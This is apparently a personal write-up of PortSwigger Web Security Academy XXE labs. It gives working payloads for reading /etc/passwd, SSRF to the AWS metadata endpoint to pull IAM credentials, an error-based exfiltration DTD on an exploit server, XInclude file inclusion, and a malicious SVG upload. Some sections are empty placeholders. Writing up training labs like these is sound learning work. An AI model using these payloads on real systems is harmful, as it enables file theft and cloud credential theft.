# XXE Injection - PortSwigger Web Security Academy

![XXE Injection](images/overview/xxe.png)

﷽

## Concept

XXE (XML External Entity) injection exploits XML parsers that resolve external entities. User-supplied XML with `<!ENTITY xxe SYSTEM "file:///etc/passwd">` causes the parser to include local file contents in the response. Can also trigger SSRF via `http://` entities. Root cause: parser configured to resolve external entities by default + unsanitized XML input. Fix: disable external entity resolution and DTD processing.

---

<details>
<summary>1. Exploiting XXE using external entities to retrieve files</summary>

**Screenshots:**

![Baseline stockcheck XML request](images/01-external-entity-file-retrieval/01-baseline-stockcheck-xml-request.png)
![Baseline stock response 644](images/01-external-entity-file-retrieval/02-baseline-stock-response-644.png)
![XXE etc/passwd invalid product ID](images/01-external-entity-file-retrieval/03-xxe-etc-passwd-invalid-product-id.png)

Endpoint: `POST /product/stock` accepts XML. Baseline returns `644` (product count).

**Payload - read `/etc/passwd`:**

```http
POST /product/stock HTTP/2
Host: <target>.web-security-academy.net
Cookie: session=<session>
Content-Type: application/xml

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE stockcheck [
<!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<stockcheck>
<productid>&xxe;</productid>
<storeid>1</storeid>
</stockcheck>
```

Response: `400 Bad Request` with `Invalid product ID: root:x:0:0:root:/root:/bin/bash...` — full `/etc/passwd` leaked in error message.

Root cause: XML parser resolves `SYSTEM` entity pointing to local file, injects content into `<productid>` validation error.

</details>

---

<details>
<summary>2. Exploiting XXE to perform SSRF attacks</summary>

**Screenshots:**

![Baseline stockcheck XML request](images/02-xxe-to-ssrf/01-baseline-stockcheck-xml-request.png)
![Control test etc/passwd](images/02-xxe-to-ssrf/02-control-test-etc-passwd.png)
![HTTP localhost connection refused](images/02-xxe-to-ssrf/03-http-localhost-connection-refused.png)
![Metadata IP returns latest](images/02-xxe-to-ssrf/04-metadata-ip-returns-latest.png)
![Metadata latest returns meta-data](images/02-xxe-to-ssrf/05-metadata-latest-returns-meta-data.png)
![Metadata meta-data returns iam](images/02-xxe-to-ssrf/06-metadata-meta-data-returns-iam.png)
![Metadata iam returns security-credentials](images/02-xxe-to-ssrf/07-metadata-iam-returns-security-credentials.png)
![Metadata security-credentials returns admin](images/02-xxe-to-ssrf/08-metadata-security-credentials-returns-admin.png)
![Metadata admin returns credentials JSON](images/02-xxe-to-ssrf/09-metadata-admin-returns-credentials-json.png)

Same endpoint. Use `SYSTEM "http://..."` for SSRF.

**Payloads:**

```xml
<!-- Control: local file -->
<!ENTITY xxe SYSTEM "file:///etc/passwd">

<!-- SSRF: internal host -->
<!ENTITY xxe SYSTEM "http://localhost">

<!-- AWS Metadata service enumeration -->
<!ENTITY xxe SYSTEM "http://169.254.169.254/latest">
<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data">
<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam">
<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials">
<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/admin">
```

Metadata enumeration returns AWS credentials JSON (`AccessKeyId`, `SecretAccessKey`, `Token`, `Expiration`).

Root cause: XML parser resolves `http://` entities, enabling SSRF to internal services (localhost, cloud metadata).

</details>

---

<details>
<summary>3. Blind XXE with out-of-band interaction</summary>

**Screenshots:**

*No screenshots available yet for this section, maybe next time*

</details>

---

<details>
<summary>4. Blind XXE with out-of-band interaction via XML parameter entities</summary>

**Screenshots:**

*No screenshots available yet for this section, maybe next time*

</details>

---

<details>
<summary>5. Exploiting blind XXE to exfiltrate data using a malicious external DTD</summary>

**Screenshots:**

*No screenshots available yet for this section, maybe next time*

</details>

---

<details>
<summary>6. Exploiting blind XXE to retrieve data via error messages</summary>

**Screenshots:**

![Exploit server hosted external DTD](images/06-blind-xxe-error-messages/01-exploit-server-hosted-external-dtd.png)
![Baseline stockcheck XML request](images/06-blind-xxe-error-messages/02-baseline-stockcheck-xml-request.png)
![Error message leaks etc/passwd](images/06-blind-xxe-error-messages/03-error-message-leaks-etc-passwd.png)

**Payload (hosted DTD on exploit server):**

```xml
<!-- malicious.dtd -->
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'file:///invalid/%file;'>">
%eval;
%exfil;
```

```xml
<!-- Request -->
<!DOCTYPE stockcheck [
<!ENTITY % dtd SYSTEM "http://<exploit-server>/malicious.dtd">
%dtd;
]>
<stockcheck><productid>1</productid><storeid>1</storeid></stockcheck>
```

Error-based exfiltration: DTD constructs invalid file path `file:///invalid/<passwd-contents>`, parser error leaks `/etc/passwd` in `Invalid product ID:` message.

Root cause: XML parser error messages include resolved entity content when path resolution fails.

</details>

---

<details>
<summary>7. Exploiting XInclude to retrieve files</summary>

**Screenshots:**

![Baseline product stock form request](images/07-xinclude-file-retrieval/01-baseline-product-stock-form-request.png)
![Baseline stock response 502](images/07-xinclude-file-retrieval/02-baseline-stock-response-502.png)
![XInclude etc/passwd invalid product ID](images/07-xinclude-file-retrieval/03-xinclude-etc-passwd-invalid-product-id.png)

Endpoint: `POST /product/stock` with form data (`application/x-www-form-urlencoded`).

**Payload - XInclude in `productId` parameter:**

```http
POST /product/stock HTTP/2
Host: <target>.web-security-academy.net
Cookie: session=<session>
Content-Type: application/x-www-form-urlencoded

productId=<xi:include parse="text" href="file:///etc/passwd" xmlns:xi="http://www.w3.org/2001/XInclude"/>&storeid=1
```

Response: `400 Bad Request` with `Invalid product ID: root:x:0:0:root:/root:/bin/bash...` — `/etc/passwd` leaked.

Root cause: Application processes XInclude directives in XML-parsed form fields, allowing file inclusion without DOCTYPE.

</details>

---

<details>
<summary>8. Exploiting XXE via image file upload</summary>

**Screenshots:**

![Exploit SVG etc/hostname payload](images/08-xxe-image-file-upload/01-exploit-svg-etc-hostname-payload.png)
![Blog comment upload exploit SVG avatar](images/08-xxe-image-file-upload/02-blog-comment-upload-exploit-svg-avatar.png)
![Comment submitted thank you](images/08-xxe-image-file-upload/03-comment-submitted-thank-you.png)
![Repeater avatar SVG hostname request](images/08-xxe-image-file-upload/04-repeater-avatar-svg-hostname-request.png)
![Avatar image renders hostname](images/08-xxe-image-file-upload/05-avatar-image-renders-hostname.png)
![Repeater avatar SVG etc/passwd request](images/08-xxe-image-file-upload/06-repeater-avatar-svg-etc-passwd-request.png)
![Avatar image renders etc/passwd](images/08-xxe-image-file-upload/07-avatar-image-renders-etc-passwd.png)
![Repeater GET avatar hostname expansion](images/08-xxe-image-file-upload/08-repeater-get-avatar-hostname-expansion.png)
![Repeater GET avatar expanded entity](images/08-xxe-image-file-upload/09-repeater-get-avatar-expanded-entity.png)

SVG upload as blog comment avatar. SVG is XML, parsed by backend.

**SVG payload (`exploit.svg`):**

```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE test [
<!ENTITY xxe SYSTEM "file:///etc/hostname">
]>
<svg width="128px" height="128px" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" version="1.1">
<text font-size="16" x="0" y="16">&xxe;</text>
</svg>
```

**Upload request (multipart/form-data):**

```http
POST /post/comment HTTP/2
Host: <target>.web-security-academy.net
Cookie: session=<session>
Content-Type: multipart/form-data; boundary=----boundary

------boundary
Content-Disposition: form-data; name="avatar"; filename="exploit.svg"
Content-Type: image/svg+xml

<?xml version="1.0" standalone="yes"?>
<!DOCTYPE test [
<!ENTITY xxe SYSTEM "file:///etc/hostname">
]>
<svg ...><text font-size="16" x="0" y="16">&xxe;</text></svg>
------boundary
Content-Disposition: form-data; name="csrf"
<token>
------boundary
Content-Disposition: form-data; name="postId"
2
------boundary
Content-Disposition: form-data; name="email"
attacker@burpsuite.com
------boundary
Content-Disposition: form-data; name="website"
https://<target>.web-security-academy.net
------boundary--
```

**Retrieve rendered avatar:**

```http
GET /post/comment/avatars?filename=<n>.png HTTP/2
Host: <target>.web-security-academy.net
```

Response renders file contents (hostname, `/etc/passwd`) as text inside the SVG image.

Root cause: SVG upload processed by XML parser with external entity resolution enabled.

</details>

---

<details>
<summary>9. Exploiting XXE to retrieve data by repurposing a local DTD</summary>

**Screenshots:**

*No screenshots available yet for this section, maybe next time*

</details>